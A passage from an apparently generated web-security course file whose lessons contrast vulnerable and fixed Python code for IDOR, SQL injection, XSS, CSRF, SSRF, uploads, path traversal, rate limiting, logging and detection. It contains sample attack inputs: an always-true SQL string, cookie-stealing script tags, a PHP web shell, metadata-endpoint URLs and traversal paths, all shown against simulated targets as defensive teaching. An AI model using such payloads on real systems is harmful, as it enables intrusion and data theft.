  sara requests 9999: {'error': 'not found'}
secure endpoint:
  sara requests 1001: {'owner': 'sara', 'total': 120}
  sara requests 1002: {'error': 'not found'}
  sara requests 9999: {'error': 'not found'}

sara may see ['1001', '1003']; ids are guessable, so every request must be checked`,
    algorithmExplanation: "An insecure direct object reference happens when an application uses an identifier from the request to fetch data without checking that the current user may see that object. Sequential ids make it trivial: change 1001 to 1002 and read someone else's invoice. Hiding the link is not a fix, and neither are random identifiers alone — the check is. Verify ownership (or role) on every request, at the point where the object is loaded, and return the same 'not found' answer for objects that do not exist and objects the user may not see, so the response does not reveal which ids are real.",
    steps: [
        { line: 7, text: "The insecure version trusts the id from the request." },
        { line: 13, text: "The secure version checks ownership before returning anything." },
        { line: 14, text: "One answer for both cases, so the response does not confirm that id 1002 exists." },
        { line: 17, text: "Sara reads Omar's invoice simply by changing the number." },
        { line: 21, text: "The same request now returns not found." },
        { line: 25, text: "Sara's own invoices are still available — the fix does not block legitimate access." },
    ],
    challenge: {
        title: "Check It Once",
        difficulty: "Advanced",
        description: "Repeating the check in every handler invites mistakes. Write load_owned(model, object_id, user) used by all handlers, and show that a handler forgetting the check cannot compile without it.",
        hint: "Have the loader take the user as a required argument, so an endpoint cannot fetch an object without providing one."
    }
},
{
    id: 2248,
    order: 887.006,
    title: "SQL Injection and Parameterised Queries",
    category: "cyber-security",
    tag: "Web Security • Injection",
    description: "Build a small local database, watch a string-concatenated query fall to a classic input, and fix it with parameters — in a private in-memory database.",
    concepts: ["SQL injection", "parameterised queries", "input handling", "least privilege"],
    codeExample: `import sqlite3

db = sqlite3.connect(":memory:")          # a private in-memory database
db.executescript("""
CREATE TABLE products (id INTEGER, name TEXT, owner TEXT, secret_cost REAL);
INSERT INTO products VALUES (1, 'Blue mug', 'shop', 4.5), (2, 'Red mug', 'shop', 5.0),
                            (3, 'Internal prototype', 'lab', 99.0);
""")

def search_vulnerable(term):
    query = f"SELECT name FROM products WHERE owner = 'shop' AND name LIKE '%{term}%'"
    return [row[0] for row in db.execute(query)]

def search_safe(term):
    query = "SELECT name FROM products WHERE owner = 'shop' AND name LIKE ?"
    return [row[0] for row in db.execute(query, (f"%{term}%",))]

print("normal search:", search_vulnerable("mug"))
attack = "%' OR 1=1 --"
print("crafted input: ", search_vulnerable(attack))
print("  -> the condition became always true and the lab row leaked")
print()
print("parameterised, same input:", search_safe(attack))
print("  -> the input is treated as text to search for, not as SQL")`,
    output: `normal search: ['Blue mug', 'Red mug']
crafted input:  ['Blue mug', 'Red mug', 'Internal prototype']
  -> the condition became always true and the lab row leaked

parameterised, same input: []
  -> the input is treated as text to search for, not as SQL`,
    algorithmExplanation: "SQL injection happens when user input is glued into a query string: the input can close a quote and add its own SQL, changing what the query does. The classic ' OR '1'='1 turns a filter into 'always true' and returns rows the user should never see. Escaping by hand is error-prone; the fix is parameterised queries, where the database receives the query and the values separately and never interprets a value as SQL. Add defence in depth: a database user with only the permissions the application needs, so even a successful injection is limited. This demonstration runs against a private in-memory database.",
    steps: [
        { line: 3, text: "A temporary database that exists only inside this program." },
        { line: 11, text: "The vulnerable version builds SQL by string formatting." },
        { line: 15, text: "The safe version uses a placeholder." },
        { line: 16, text: "Values travel separately from the query text." },
        { line: 19, text: "Input that closes the string, adds an always-true condition and comments out the rest." },
        { line: 23, text: "With parameters the same input finds nothing: it is just text." },
    ],
    challenge: {
        title: "Table Names Cannot Be Parameters",
        difficulty: "Advanced",
        description: "Placeholders work for values, not identifiers. Write sort_products(column) that accepts a column name only from an allow-list, and show what happens to a request for a column that is not on the list.",
        hint: "ALLOWED = {'name', 'id'}; reject anything else instead of interpolating it into the query."
    }
},
{
    id: 2249,
    order: 887.007,
    title: "Cross-Site Scripting and Output Encoding",
    category: "cyber-security",
    tag: "Web Security • Injection",
    description: "Render user input into HTML unsafely and then safely, and see why the correct escaping depends on where the value is placed.",
    concepts: ["XSS", "output encoding", "context-aware escaping", "CSP"],
    codeExample: `import html

comment = '<script>steal(document.cookie)</script>'
nickname = 'Omar" onmouseover="alert(1)'

print("unsafe page body:")
print(f"  <p>{comment}</p>")
print("safe page body:")
print(f"  <p>{html.escape(comment)}</p>")

print()
print("unsafe attribute:")
print(f'  <input value="{nickname}">')
print("safe attribute (quotes escaped too):")
print(f'  <input value="{html.escape(nickname, quote=True)}">')

print()
url = 'javascript:alert(1)'
safe_url = url if url.startswith(("https://", "/")) else "#"
print(f"unsafe link: <a href=\\"{url}\\">click</a>")
print(f"safe link:   <a href=\\"{safe_url}\\">click</a>  (scheme checked against an allow-list)")`,
    output: `unsafe page body:
  <p><script>steal(document.cookie)</script></p>
safe page body:
  <p>&lt;script&gt;steal(document.cookie)&lt;/script&gt;</p>

unsafe attribute:
  <input value="Omar" onmouseover="alert(1)">
safe attribute (quotes escaped too):
  <input value="Omar&quot; onmouseover=&quot;alert(1)">

unsafe link: <a href="javascript:alert(1)">click</a>
safe link:   <a href="#">click</a>  (scheme checked against an allow-list)`,
    algorithmExplanation: "Cross-site scripting happens when user input is inserted into a page and the browser treats it as code. The defence is to encode output for the context it lands in: HTML text needs <, > and & escaped; an attribute value also needs quotes escaped, or an attacker closes the attribute and adds an event handler; a URL attribute needs its scheme checked, because javascript: executes. Templating engines usually escape HTML automatically — but not URLs, and not inside script blocks. A Content-Security-Policy is the safety net that blocks injected scripts when encoding is missed.",
    steps: [
        { line: 3, text: "Input aimed at the page body." },
        { line: 4, text: "Input aimed at an attribute: it closes the quote and adds an event handler." },
        { line: 9, text: "Escaping turns the tag into harmless text." },
        { line: 15, text: "quote=True also escapes the double quotes that would break out of the attribute." },
        { line: 19, text: "URLs need a scheme allow-list: javascript: must never be rendered." },
        { line: 21, text: "Three contexts, three different rules — encoding is not one-size-fits-all." },
    ],
    challenge: {
        title: "JSON in a Script Block",
        difficulty: "Advanced",
        description: "Embedding data in <script>var user = {...}</script> has its own rule: the sequence </script> inside a string ends the block. Write safe_json(value) that escapes '<' as '\\\\u003c' and demonstrate it with a nickname containing </script>.",
        hint: "json.dumps(value).replace('<', '\\\\u003c') is the common fix."
    }
},
{
    id: 2250,
    order: 887.008,
    title: "Cross-Site Request Forgery",
    category: "cyber-security",
    tag: "Web Security • Requests",
    description: "Show how another site can make a browser send an authenticated request, then block it with per-session CSRF tokens and SameSite cookies.",
    concepts: ["CSRF", "synchronizer token", "SameSite", "state-changing requests"],
    codeExample: `import hmac
import hashlib
import secrets

SECRET = b"server signing key"
session_id = "sess-abc123"

def csrf_token(session_id):
    return hmac.new(SECRET, session_id.encode(), hashlib.sha256).hexdigest()[:32]

def transfer(request, cookies):
    if not cookies.get("session"):
        return "rejected: not signed in"
    if request.get("method") != "POST":
        return "rejected: state-changing requests must be POST"
    if not hmac.compare_digest(request.get("csrf", ""), csrf_token(cookies["session"])):
        return "rejected: missing or wrong CSRF token"
    return f"transferred {request['amount']} to {request['to']}"

cookies = {"session": session_id}
own_form = {"method": "POST", "csrf": csrf_token(session_id), "amount": 50, "to": "landlord"}
print("request from our own page:", transfer(own_form, cookies))

forged = {"method": "POST", "amount": 5000, "to": "attacker"}
print("request forged by evil.test:", transfer(forged, cookies))
print("  the browser attached the session cookie, but the attacker cannot read the token")
print()
print("SameSite=Lax on the session cookie stops the cookie being sent at all,")
print("so the request would fail the first check as well - two independent defences.")`,
    output: `request from our own page: transferred 50 to landlord
request forged by evil.test: rejected: missing or wrong CSRF token
  the browser attached the session cookie, but the attacker cannot read the token

SameSite=Lax on the session cookie stops the cookie being sent at all,
so the request would fail the first check as well - two independent defences.`,
    algorithmExplanation: "A browser attaches cookies to requests based on their destination, not their origin, so a page on another site can make an authenticated request on the user's behalf. The standard defence is a synchronizer token: the server puts a secret, session-bound value in its own forms and requires it on every state-changing request. The attacker's page cannot read that token because the same-origin policy stops it reading your pages. SameSite cookies add a second, independent layer by stopping the cookie from being sent cross-site. Use both, and never make state-changing requests with GET.",
    steps: [
        { line: 8, text: "The token is derived from the session with a server-side key, so it is unguessable and session-bound." },
        { line: 14, text: "State-changing actions must not be reachable by a simple link or image." },
        { line: 16, text: "Compare the submitted token in constant time." },
        { line: 21, text: "Our own page includes the token, so the transfer succeeds." },
        { line: 24, text: "The attacker's page can send the request but cannot supply the token." },
        { line: 28, text: "A second, independent defence that stops the cookie being sent at all." },
    ],
    challenge: {
        title: "Rotate on Login",
        difficulty: "Advanced",
        description: "Make the token depend on a per-session random value stored server-side rather than the session id alone, and confirm that logging out and back in invalidates old tokens.",
        hint: "Store a random csrf secret in the session record and include it in the HMAC input."
    }
},
{
    id: 2251,
    order: 887.009,
    title: "Server-Side Request Forgery",
    category: "cyber-security",
    tag: "Web Security • Requests",
    description: "Validate URLs that your server will fetch on a user's behalf: allow only public HTTP(S) destinations, and block loopback, private and cloud-metadata addresses.",
    concepts: ["SSRF", "URL validation", "allow-lists", "cloud metadata"],
    codeExample: `import ipaddress
from urllib.parse import urlsplit

# In a real service, resolve the hostname to addresses first; here the mapping is fixed.
DNS = {
    "images.example.test": "93.184.216.34",
    "internal.example.test": "10.4.0.3",
    "metadata.evil.test": "169.254.169.254",
    "localhost": "127.0.0.1",
}

def fetch_allowed(url):
    parts = urlsplit(url)
    if parts.scheme not in ("http", "https"):
        return False, f"scheme {parts.scheme!r} not allowed"
    address = DNS.get(parts.hostname)
    if address is None:
        return False, "hostname does not resolve"
    ip = ipaddress.ip_address(address)
    if ip.is_private or ip.is_loopback or ip.is_link_local or ip.is_reserved:
        return False, f"resolves to internal address {address}"
    return True, f"allowed -> {address}"

for url in ["https://images.example.test/logo.png",
            "http://internal.example.test/admin",
            "http://metadata.evil.test/latest/meta-data/",
            "http://localhost:6379/",
            "file:///etc/passwd"]:
    ok, reason = fetch_allowed(url)
    print(f"{'ALLOW' if ok else 'BLOCK'}  {url:<45} {reason}")`,
    output: `ALLOW  https://images.example.test/logo.png          allowed -> 93.184.216.34
BLOCK  http://internal.example.test/admin            resolves to internal address 10.4.0.3
BLOCK  http://metadata.evil.test/latest/meta-data/   resolves to internal address 169.254.169.254
BLOCK  http://localhost:6379/                        resolves to internal address 127.0.0.1
BLOCK  file:///etc/passwd                            scheme 'file' not allowed`,
    algorithmExplanation: "Features that fetch a user-supplied URL — link previews, webhooks, image imports — can be turned against the server: from inside the network, a request reaches private services and, in the cloud, the metadata endpoint at 169.254.169.254 that can hand out credentials. Validation must check the scheme and, crucially, the resolved address rather than the hostname text, because any name can point anywhere. Block private, loopback, link-local and reserved ranges, prefer an allow-list of destinations, and disable redirects or re-validate after each one, since a redirect can move the request to an internal address.",
    steps: [
        { line: 5, text: "Hostname to address mapping, standing in for real resolution." },
        { line: 14, text: "Only HTTP and HTTPS; file: and gopher: have no place here." },
        { line: 16, text: "Resolve the name — validation must look at the address, not the text." },
        { line: 20, text: "Block internal ranges, including the cloud metadata address." },
        { line: 24, text: "Five requests: one legitimate image and four that reach inside the network." },
        { line: 30, text: "Only the public image host is allowed through." },
    ],
    challenge: {
        title: "Re-Validate After Redirects",
        difficulty: "Advanced",
        description: "Simulate a redirect chain: the first URL is public but redirects to http://internal.example.test/admin. Follow up to three redirects, validating every hop, and block the chain when any hop fails.",
        hint: "Keep a loop over hops and call fetch_allowed() on each new location."
    }
},
{
    id: 2252,
    order: 887.01,
    title: "File Upload Validation",
    category: "cyber-security",
    tag: "Web Security • Input",
    description: "Validate uploads by extension allow-list, declared type, real content signature and size, and store them under generated names.",
    concepts: ["file uploads", "magic bytes", "allow-lists", "safe storage"],
    codeExample: `import secrets

ALLOWED = {"png": b"\\x89PNG", "jpg": b"\\xff\\xd8\\xff", "pdf": b"%PDF"}
MAX_BYTES = 2_000_000

uploads = [
    {"name": "holiday.png", "declared": "image/png", "content": b"\\x89PNG....pixels",
     "size": 40_000},
    {"name": "invoice.pdf", "declared": "application/pdf", "content": b"%PDF-1.7...",
     "size": 120_000},
    {"name": "avatar.png", "declared": "image/png", "content": b"<?php system($_GET['c']); ?>",
     "size": 60},
    {"name": "huge.jpg", "declared": "image/jpeg", "content": b"\\xff\\xd8\\xff...",
     "size": 9_000_000},
    {"name": "notes.txt", "declared": "text/plain", "content": b"hello", "size": 12},
]

for upload in uploads:
    extension = upload["name"].rsplit(".", 1)[-1].lower()
    problems = []
    if extension not in ALLOWED:
        problems.append(f"extension .{extension} not allowed")
    elif not upload["content"].startswith(ALLOWED[extension]):
        problems.append("content does not match its extension")
    if upload["size"] > MAX_BYTES:
        problems.append(f"{upload['size']:,} bytes over the {MAX_BYTES:,} limit")
    stored = f"{secrets.token_hex(8)}.{extension}" if not problems else "-"
    print(f"{upload['name']:<13} {', '.join(problems) or 'accepted'}")`,
    output: `holiday.png   accepted
invoice.pdf   accepted
avatar.png    content does not match its extension
huge.jpg      9,000,000 bytes over the 2,000,000 limit
notes.txt     extension .txt not allowed`,
    algorithmExplanation: "An upload is untrusted input that the server stores and may later serve. Check four things: the extension against a short allow-list, the declared content type, the actual first bytes of the file (the magic number, which the client cannot fake without changing the real content), and the size. Store files under a generated name outside the web root, serve them from a separate domain with a forced Content-Type and Content-Disposition, and never let the upload directory execute code — the third upload here is a PHP web shell wearing a .png name.",
    steps: [
        { line: 3, text: "Allowed extensions and the bytes each format really starts with." },
        { line: 21, text: "Anything outside the allow-list is rejected, including .txt here." },
        { line: 23, text: "The avatar claims to be a PNG but its content is PHP code." },
        { line: 25, text: "Size limits protect storage and prevent denial of service." },
        { line: 27, text: "Accepted files get a generated name, never the user's." },
        { line: 28, text: "Two uploads accepted, three rejected with specific reasons." },
    ],
    challenge: {
        title: "Double Extensions",
        difficulty: "Advanced",
        description: "Some servers execute a file named avatar.php.png. Reject any filename containing more than one extension, and test it with 'shell.php.png' and 'report.final.pdf' — the second should still be handled sensibly.",
        hint: "Split on '.' and check whether any part other than the last is a known executable extension."
    }
},
{
    id: 2253,
    order: 887.011,
    title: "Path Traversal",
    category: "cyber-security",
    tag: "Web Security • Input",
    description: "Turn a user-supplied filename into a path safely: resolve it and confirm the result is still inside the intended directory.",
    concepts: ["path traversal", "canonical paths", "directory containment", "safe joins"],
    codeExample: `from pathlib import PurePosixPath

BASE = PurePosixPath("/srv/app/uploads")

def unsafe_path(name):
    return BASE / name

def safe_path(name):
    candidate = PurePosixPath(BASE / name)
    resolved = PurePosixPath(*_normalise(candidate.parts))
    if not resolved.is_relative_to(BASE):
        raise ValueError(f"refused: {name!r} escapes the upload directory")
    return resolved

def _normalise(parts):
    out = []
    for part in parts:
        if part == "..":
            if out and out[-1] != "/":
                out.pop()
        elif part not in (".",):
            out.append(part)
    return out

for name in ["report.pdf", "images/logo.png", "../../etc/passwd", "a/../../../etc/shadow"]:
    print(f"{name:<24} unsafe -> {unsafe_path(name)}")
    try:
        print(f"{'':<24} safe   -> {safe_path(name)}")
    except ValueError as error:
        print(f"{'':<24} safe   -> {error}")`,
    output: `report.pdf               unsafe -> /srv/app/uploads/report.pdf
                         safe   -> /srv/app/uploads/report.pdf
images/logo.png          unsafe -> /srv/app/uploads/images/logo.png
                         safe   -> /srv/app/uploads/images/logo.png
../../etc/passwd         unsafe -> /srv/app/uploads/../../etc/passwd
                         safe   -> refused: '../../etc/passwd' escapes the upload directory
a/../../../etc/shadow    unsafe -> /srv/app/uploads/a/../../../etc/shadow
                         safe   -> refused: 'a/../../../etc/shadow' escapes the upload directory`,
    algorithmExplanation: "If a filename from a request is joined to a directory without checks, '../' segments walk out of it and reach any file the process can read. The fix is not to search for '../' — encodings and symbolic links defeat that — but to build the full path, resolve it to its canonical form, and verify that the result is still inside the intended directory. In real code use Path.resolve() (which also follows symlinks) and Path.is_relative_to(base); this lesson normalises manually so the mechanism is visible without touching the filesystem.",
    steps: [
        { line: 3, text: "The only directory the application may serve files from." },
        { line: 5, text: "A plain join: the '..' segments survive into the final path." },
        { line: 10, text: "Normalise the path the way the operating system would." },
        { line: 11, text: "The containment check: the resolved path must still be inside the base." },
        { line: 15, text: "'..' removes the previous component; '.' is dropped." },
        { line: 25, text: "Two legitimate names resolve inside the directory; two traversal attempts are refused." },
    ],
    challenge: {
        title: "Encoded Traversal",
        difficulty: "Intermediate",
        description: "Attackers also send %2e%2e%2f. Decode the name with urllib.parse.unquote() before validating, and confirm that '%2e%2e%2fetc%2fpasswd' is refused.",
        hint: "Decode first, then normalise and check containment — order matters."
    }
},
{
    id: 2254,
    order: 887.012,
    title: "Rate Limiting and Lockout",
    category: "cyber-security",
    tag: "Web Security • Abuse",
    description: "Protect a login endpoint with a sliding-window rate limit per address and a per-account lockout, and see how each stops a different kind of abuse.",
    concepts: ["rate limiting", "sliding window", "account lockout", "denial of service"],
    codeExample: `from collections import defaultdict, deque

WINDOW, MAX_PER_WINDOW = 60, 5          # 5 attempts per address per minute
LOCK_AFTER, LOCK_FOR = 10, 900          # 10 failures locks the account for 15 minutes

attempts = defaultdict(deque)
failures = defaultdict(int)
locked_until = {}

def login_attempt(ip, account, now, correct):
    window = attempts[ip]
    while window and now - window[0] > WINDOW:
        window.popleft()
    if len(window) >= MAX_PER_WINDOW:
        return "rate limited: too many attempts from this address"
    window.append(now)
    if locked_until.get(account, 0) > now:
        return f"account locked for another {locked_until[account] - now}s"
    if not correct:
        failures[account] += 1
        if failures[account] >= LOCK_AFTER:
            locked_until[account] = now + LOCK_FOR
            return "wrong password - account now locked"
        return "wrong password"
    failures[account] = 0
    return "signed in"

for second in range(0, 7):
    print(f"t={second:<3} 203.0.113.9 -> {login_attempt('203.0.113.9', 'sara', second, False)}")
print()
for n in range(4):
    login_attempt("198.51.100.5", "omar", 100 + n * 70, False)
print("omar failure count:", failures["omar"])
print("t=500 correct password:", login_attempt("198.51.100.5", "omar", 500, True))`,
    output: `t=0   203.0.113.9 -> wrong password
t=1   203.0.113.9 -> wrong password
t=2   203.0.113.9 -> wrong password
t=3   203.0.113.9 -> wrong password
t=4   203.0.113.9 -> wrong password
t=5   203.0.113.9 -> rate limited: too many attempts from this address
t=6   203.0.113.9 -> rate limited: too many attempts from this address

omar failure count: 4
t=500 correct password: signed in`,
    algorithmExplanation: "Two limits protect a login endpoint from different problems. A rate limit per source address stops one client hammering the form — a sliding window keeps the timestamps of recent attempts and refuses when too many fall inside it. A per-account failure counter stops a slow, distributed attack against one account, but lockout is itself a denial-of-service risk: an attacker can lock users out deliberately. Prefer increasing delays, CAPTCHAs or step-up verification, lock for a limited time rather than permanently, and always alert the account owner.",
    steps: [
        { line: 6, text: "A deque of recent attempt times per address." },
        { line: 12, text: "Drop timestamps that have slid out of the window." },
        { line: 14, text: "The sixth attempt within a minute is refused, whatever the password." },
        { line: 17, text: "A locked account is refused even with the right password." },
        { line: 21, text: "Ten failures lock the account for fifteen minutes." },
        { line: 34, text: "Spread-out attempts stay under the rate limit, so the counter matters as well." },
    ],
    challenge: {
        title: "Exponential Delay",
        difficulty: "Intermediate",
        description: "Replace the hard lockout with a delay that doubles after each failure (1s, 2s, 4s, …, capped at 60s) and print the delay a user would face after 1, 3 and 6 failures.",
        hint: "delay = min(60, 2 ** (failures - 1)); it slows attackers without locking anyone out."
    }
},
{
    id: 2255,
    order: 887.013,
    title: "Security Logging without Leaking Secrets",
    category: "cyber-security",
    tag: "Web Security • Monitoring",
    description: "Log the security events that matter for investigations while redacting passwords, tokens and card numbers, and see what a good log line contains.",
    concepts: ["security logging", "redaction", "log fields", "investigations"],
    codeExample: `import re

REDACT = [
    (re.compile(r"(password=)[^&\\s]+"), r"\\1[REDACTED]"),
    (re.compile(r"(Authorization: Bearer )\\S+"), r"\\1[REDACTED]"),
    (re.compile(r"\\b\\d{13,16}\\b"), "[CARD]"),
]

def log_event(kind, user, ip, detail="", result="ok"):
    for pattern, replacement in REDACT:
        detail = pattern.sub(replacement, detail)
    print(f"ts=2026-09-01T09:15:00Z event={kind} user={user} ip={ip}",
          f"result={result} detail={detail!r}")

log_event("login", "sara", "198.51.100.23", "password=river-maple-7", "failure")
log_event("login", "sara", "198.51.100.23", "", "success")
log_event("password_change", "sara", "198.51.100.23", "", "success")
log_event("payment", "omar", "203.0.113.4", "card=4539148803436467 amount=120", "success")
log_event("api_call", "svc-reports", "10.3.0.9", "Authorization: Bearer eyJhbGciOi", "ok")
log_event("permission_denied", "omar", "203.0.113.4", "resource=/admin/users", "denied")`,
    output: `ts=2026-09-01T09:15:00Z event=login user=sara ip=198.51.100.23 result=failure detail='password=[REDACTED]'
ts=2026-09-01T09:15:00Z event=login user=sara ip=198.51.100.23 result=success detail=''
ts=2026-09-01T09:15:00Z event=password_change user=sara ip=198.51.100.23 result=success detail=''
ts=2026-09-01T09:15:00Z event=payment user=omar ip=203.0.113.4 result=success detail='card=[CARD] amount=120'
ts=2026-09-01T09:15:00Z event=api_call user=svc-reports ip=10.3.0.9 result=ok detail='Authorization: Bearer [REDACTED]'
ts=2026-09-01T09:15:00Z event=permission_denied user=omar ip=203.0.113.4 result=denied detail='resource=/admin/users'`,
    algorithmExplanation: "Security logs are what an investigation has to work with, so they must record the events that matter — logins and failures, password and email changes, permission denials, privileged actions, payments — each with who, where, when and the outcome. They must not record the secrets themselves: passwords, tokens, card numbers and session identifiers have no place in a log that many people can read and that is shipped to third-party systems. Redact at the logging layer so no caller can leak by accident, and keep the format consistent so it can be searched and correlated.",
    steps: [
        { line: 3, text: "Patterns for the values that must never be logged." },
        { line: 9, text: "One function owns the format, so every event has the same fields." },
        { line: 11, text: "Redaction happens inside the logger, not at each call site." },
        { line: 15, text: "A failed login keeps the useful context but not the password." },
        { line: 18, text: "The card number is replaced before the line is written." },
        { line: 20, text: "Denied access attempts are exactly what investigations look for." },
    ],
    challenge: {
        title: "Structured Logs",
        difficulty: "Intermediate",
        description: "Emit each event as a JSON object instead of a text line, add a request_id field, and show how that id lets you follow one request across several events.",
        hint: "json.dumps(dict) per line is the format most log systems parse best."
    }
},
{
    id: 2256,
    order: 887.014,
    title: "Mini Project: A Web Security Review",
    category: "cyber-security",
    tag: "Web Security • Project",
    description: "Run the module's checks over one application's configuration and produce a ranked review with OWASP-style categories and concrete fixes.",
    concepts: ["security review", "OWASP categories", "prioritisation", "remediation"],
    codeExample: `app = {
    "headers": {"X-Content-Type-Options": "nosniff"},
    "session_cookie": "session=abc; Path=/",
    "login": {"uniform_errors": False, "rate_limited": False},
    "queries": "parameterised",
    "uploads": {"extension_allowlist": True, "content_check": False},
    "object_access": "ownership checked",
}
CATEGORY = {
    "headers": "A05 Security Misconfiguration",
    "cookies": "A07 Identification and Authentication Failures",
    "login": "A07 Identification and Authentication Failures",
    "uploads": "A03 Injection / unrestricted upload",
}

findings = []
for header in ("Content-Security-Policy", "Strict-Transport-Security", "X-Frame-Options"):
    if header not in app["headers"]:
        findings.append(("medium", "headers", f"{header} missing", f"add {header}"))
for flag in ("HttpOnly", "Secure", "SameSite"):
    if flag.lower() not in app["session_cookie"].lower():
        findings.append(("high", "cookies", f"session cookie has no {flag}",
                         f"set {flag} on the cookie"))
if not app["login"]["uniform_errors"]:
    findings.append(("medium", "login", "login messages reveal which accounts exist",
                     "return one message for every failure"))
if not app["login"]["rate_limited"]:
    findings.append(("high", "login", "no rate limit on login", "limit attempts per address"))
if not app["uploads"]["content_check"]:
    findings.append(("high", "uploads", "uploads not checked against file signatures",
                     "verify magic bytes and store outside the web root"))

order = {"high": 0, "medium": 1, "low": 2}
print(f"{len(findings)} findings\\n")
for severity, area, issue, fix in sorted(findings, key=lambda f: order[f[0]]):
    print(f"[{severity:<6}] {CATEGORY[area]}\\n          {issue}\\n          fix: {fix}")`,
    output: `9 findings

[high  ] A07 Identification and Authentication Failures
          session cookie has no HttpOnly
          fix: set HttpOnly on the cookie
[high  ] A07 Identification and Authentication Failures
          session cookie has no Secure
          fix: set Secure on the cookie
[high  ] A07 Identification and Authentication Failures
          session cookie has no SameSite
          fix: set SameSite on the cookie
[high  ] A07 Identification and Authentication Failures
          no rate limit on login
          fix: limit attempts per address
[high  ] A03 Injection / unrestricted upload
          uploads not checked against file signatures
          fix: verify magic bytes and store outside the web root
[medium] A05 Security Misconfiguration
          Content-Security-Policy missing
          fix: add Content-Security-Policy
[medium] A05 Security Misconfiguration
          Strict-Transport-Security missing
          fix: add Strict-Transport-Security
[medium] A05 Security Misconfiguration
          X-Frame-Options missing
          fix: add X-Frame-Options
[medium] A07 Identification and Authentication Failures
          login messages reveal which accounts exist
          fix: return one message for every failure`,
    algorithmExplanation: "A web security review checks an application against known classes of weakness and reports each finding with a category, a severity and a fix. Mapping findings to a shared taxonomy such as the OWASP Top 10 helps teams compare and track them over releases. Note what is absent from the findings: this application uses parameterised queries and checks object ownership, so injection and broken object-level access control do not appear — a review should record what is done well, not only what is broken.",
    steps: [
        { line: 1, text: "The application's current configuration, as gathered by the review." },
        { line: 9, text: "Map each area to an OWASP-style category for reporting." },
        { line: 17, text: "Check the headers baseline from the first lesson." },
        { line: 20, text: "The session cookie carries none of the three protective flags." },
        { line: 29, text: "Uploads are checked by extension only — content verification is missing." },
        { line: 35, text: "Findings ranked by severity, each with its category and fix." },
    ],
    challenge: {
        title: "Confirm the Fixes",
        difficulty: "Advanced",
        description: "Apply every recommended fix to the app dict, re-run the review, and print 'no findings' plus a list of the checks that passed, so the report also records what was verified.",
        hint: "Track the checks performed in a list and report passes alongside failures."
    }
},
/* ── end of cy_05_web ── */

/* ── expansion: cy_06_detection ─────────────────────────────────────────────
   Detection and Response: log pipelines, correlation, triage, timelines and incident handling.
   Placed after lesson #915 by `order`; ids 2257–2266. Output recorded from a real run. */
{
    id: 2257,
    order: 915.001,
    title: "Normalising Logs",
    category: "cyber-security",
    tag: "Detection & Response • Pipeline",
    description: "Parse three different log formats into one common structure so events from a web server, SSH and a firewall can be searched and correlated together.",
    concepts: ["log normalisation", "common schema", "parsers", "correlation-ready data"],
    codeExample: `import re

raw = {
    "nginx": '198.51.100.23 - - [01/Sep/2026:09:14:02] "POST /login HTTP/1.1" 401 233',
    "sshd": "Sep  1 09:14:40 srv sshd[2201]: Failed password for sara from 198.51.100.23",
    "firewall": "2026-09-01T09:15:10Z DENY src=198.51.100.23 dst=10.4.0.3 dport=5432 proto=tcp",
}

def parse_nginx(line):
    m = re.match(r'(\\S+) .* \\[(\\S+)\\] "(\\S+) (\\S+) [^"]*" (\\d+)', line)
    ip, when, method, path, status = m.groups()
    return {"time": when, "source": "nginx", "ip": ip, "user": None,
            "action": f"{method} {path}", "outcome": "failure" if status == "401" else "success"}

def parse_sshd(line):
    m = re.search(r"(Failed|Accepted) password for (\\S+) from (\\S+)", line)
    outcome, user, ip = m.groups()
    return {"time": line[:15], "source": "sshd", "ip": ip, "user": user,
            "action": "ssh login", "outcome": "failure" if outcome == "Failed" else "success"}

def parse_firewall(line):
    fields = dict(part.split("=") for part in line.split() if "=" in part)
    return {"time": line.split()[0], "source": "firewall", "ip": fields["src"], "user": None,
            "action": f"connect {fields['dst']}:{fields['dport']}",
            "outcome": "blocked" if line.split()[1] == "DENY" else "allowed"}

events = [parse_nginx(raw["nginx"]), parse_sshd(raw["sshd"]), parse_firewall(raw["firewall"])]
for event in events:
    print(event)
print()
print("same address in all three sources:", {e["ip"] for e in events})`,
    output: `{'time': '01/Sep/2026:09:14:02', 'source': 'nginx', 'ip': '198.51.100.23', 'user': None, 'action': 'POST /login', 'outcome': 'failure'}
{'time': 'Sep  1 09:14:40', 'source': 'sshd', 'ip': '198.51.100.23', 'user': 'sara', 'action': 'ssh login', 'outcome': 'failure'}
{'time': '2026-09-01T09:15:10Z', 'source': 'firewall', 'ip': '198.51.100.23', 'user': None, 'action': 'connect 10.4.0.3:5432', 'outcome': 'blocked'}

same address in all three sources: {'198.51.100.23'}`,
    algorithmExplanation: "Every system logs in its own format, so the first stage of any detection pipeline is normalisation: parse each source into one common structure with the same field names — time, source, address, user, action, outcome. Only then can you ask questions that span systems, such as 'what else did this address do in the last hour?'. Normalisation is unglamorous and it is where detection projects succeed or fail: a missing field or an unparsed timestamp quietly removes a source from every rule that follows.",
    steps: [
        { line: 3, text: "Three log lines in three different formats, all about the same address." },
        { line: 9, text: "Extract the address, time, request and status from an access-log line." },
        { line: 15, text: "The SSH parser pulls out the outcome, user and address." },
        { line: 22, text: "Firewall logs are key=value pairs, which parse simply." },
        { line: 27, text: "All three become dictionaries with identical keys." },
        { line: 31, text: "With one schema, a single query links the web failure, the SSH failure and the blocked database connection." },
    ],
    challenge: {
        title: "Normalise Timestamps",
        difficulty: "Intermediate",
        description: "The three sources use three time formats. Convert each to a datetime in UTC so events can be sorted, and print the events in chronological order.",
        hint: "datetime.strptime with a format per source; assume the current year for the syslog format."
    }
},
{
    id: 2258,
    order: 915.002,
    title: "Correlation Rules",
    category: "cyber-security",
    tag: "Detection & Response • Detection",
    description: "Write a rule that fires only when several events line up — repeated failures followed by a success from the same address within a time window — and produce an alert.",
    concepts: ["correlation", "time windows", "detection rules", "alerts"],
    codeExample: `events = [
    {"t": 0, "ip": "203.0.113.7", "user": "sara", "action": "login", "outcome": "failure"},
    {"t": 20, "ip": "203.0.113.7", "user": "sara", "action": "login", "outcome": "failure"},
    {"t": 44, "ip": "203.0.113.7", "user": "sara", "action": "login", "outcome": "failure"},
    {"t": 61, "ip": "203.0.113.7", "user": "sara", "action": "login", "outcome": "success"},
    {"t": 400, "ip": "198.51.100.9", "user": "omar", "action": "login", "outcome": "failure"},
    {"t": 900, "ip": "198.51.100.9", "user": "omar", "action": "login", "outcome": "success"},
]

WINDOW, THRESHOLD = 300, 3

def brute_force_then_success(events):
    alerts = []
    for event in events:
        if event["outcome"] != "success":
            continue
        recent = [e for e in events
                  if e["ip"] == event["ip"] and e["outcome"] == "failure"
                  and 0 <= event["t"] - e["t"] <= WINDOW]
        if len(recent) >= THRESHOLD:
            alerts.append({"rule": "brute force then success", "severity": "high",
